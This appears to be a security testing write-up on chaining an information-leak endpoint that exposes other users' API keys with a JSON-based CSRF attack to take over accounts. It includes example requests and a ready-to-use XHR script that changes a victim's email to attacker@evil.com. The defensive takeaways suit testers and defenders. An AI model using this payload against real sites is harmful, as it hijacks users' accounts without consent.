# JSON-Based CSRF Chain — Info Leak to Account Takeover

Chain: **info disclosure → credential theft → JSON CSRF → account takeover**.

Multi-role collaborative platform used JSON API requests for account updates with no CSRF token beyond API key. Shared content notification endpoint leaked other users' API keys, user IDs, and emails. Combining info leak with JSON CSRF via XMLHttpRequest enabled full ATO.

---

## Indicators

- State-changing API endpoints use PUT/PATCH/POST with JSON body
- Authorization relies on API key transmitted in JSON body rather than session-bound CSRF token
- Shared or collaborative features produce notification responses including verbose user data (API keys, user IDs, emails) belonging to other users
- No `SameSite` cookie protection, or cookies allow cross-site requests

---

## Exploitation Methodology

1. Identify state-changing endpoints using PUT/POST with JSON body; confirm they use API key parameter instead of CSRF token
2. Discover info-leak endpoints in shared/collaborative features that expose other users' API keys
3. Use leaked API key to craft JSON CSRF payload via XHR — PUT requests require XHR (HTML forms only support GET/POST)

---

## Example Requests

### Step 1: Target API endpoint missing CSRF protection

```http
PUT /api/update-location HTTP/1.1
Host: target.example.com
Content-Type: application/json

{"location": "test", "api_key": "<user_api_key>"}
```

### Step 2: Info-leak endpoint in shared content feature

```
GET /api/content/[id]/comments
```

Response leaks: user IDs, usernames, emails, API keys, workspace keys.

### Step 3: JSON CSRF via XHR using leaked API key

```html
<script>
var xhr = new XMLHttpRequest();
xhr.open("PUT", "https://target.example.com/api/update-account", true);
xhr.setRequestHeader("Content-Type", "application/json");
xhr.withCredentials = true;
xhr.send(JSON.stringify({
  "email": "attacker@evil.com",
  "api_key": "<leaked_victim_api_key>"
}));
</script>
```

---

## Key Takeaways

- **JSON CSRF requires XHR** — HTML forms only support GET/POST; PUT/PATCH require JavaScript XHR or fetch
- **SameSite cookie policy can block this attack** — verify cookie attributes before testing
- **Info-leak endpoints in collaborative features are common source of credential exposure** — shared documents, notifications, comment threads often include verbose user metadata
- **API keys in request bodies are not CSRF protection** — if API key obtainable via another vulnerability, it provides no CSRF defense
- **Check Content-Type enforcement** — if endpoint accepts `text/plain` in addition to `application/json`, form-based CSRF may also work
